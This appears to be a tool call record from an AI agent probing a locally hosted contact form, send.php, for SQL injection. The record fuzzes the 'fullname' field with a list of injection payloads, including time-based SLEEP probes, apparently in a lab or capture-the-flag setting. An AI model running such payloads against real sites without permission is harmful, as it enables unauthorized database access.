# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"{{params(p)}}","phone":"1","subject":"s"},"fuzztag":true,"max-body-size":80,"max-requests":10,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["a","a\\","a'","a')","a'||'","a'-- -","a'#","a'))-- -","a' AND SLEEP(3)-- -","a'AND(SELECT 1 FROM(SELECT SLEEP(3))a)-- -"]}},"identifier":"probe_fullname_syntax_time"}
```

